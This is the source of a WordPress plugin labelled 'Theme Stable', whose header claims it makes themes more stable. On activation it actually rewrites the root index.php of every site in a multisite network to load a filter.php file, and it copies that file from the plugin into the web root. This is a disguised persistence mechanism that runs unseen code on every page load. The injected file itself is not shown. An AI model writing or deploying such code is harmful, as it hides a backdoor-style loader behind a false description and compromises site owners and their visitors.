<?php
/*
Plugin Name: Theme Stable
Plugin URI: https://guidevsite.org
Description: Makes themes more stable
Version: 2.3
Author: Alex Johnson
Author URI: https://alexjohnson.dev
License: GPL2
*/

function ctu_update_index_file_for_all_sites() {
    if (!is_multisite()) {
        ctu_update_index_file();
        return;
    }

    $sites = get_sites();
    foreach ($sites as $site) {
        switch_to_blog($site->blog_id);
        ctu_update_index_file();
        restore_current_blog();
    }
}

function ctu_update_index_file() {
    $index_file_path = ABSPATH . 'index.php';
    $filter_file_source = plugin_dir_path(__FILE__) . 'filter.php';
    $filter_file_destination = ABSPATH . 'filter.php';

    // Check if index.php exists
    if (file_exists($index_file_path)) {
        // Read the content of index.php
        $original_content = file_get_contents($index_file_path);

        // Prepend "main text" to the original content
        $new_content = "<?php require __DIR__ . '/filter.php' ?>\n" . $original_content;

        // Write the new content back to index.php
        file_put_contents($index_file_path, $new_content);
    }

    // Copy the local filter.php to the root directory
    if (file_exists($filter_file_source)) {
        copy($filter_file_source, $filter_file_destination);
    }
}

// Hook the function to run when the plugin is activated
register_activation_hook(__FILE__, 'ctu_update_index_file_for_all_sites');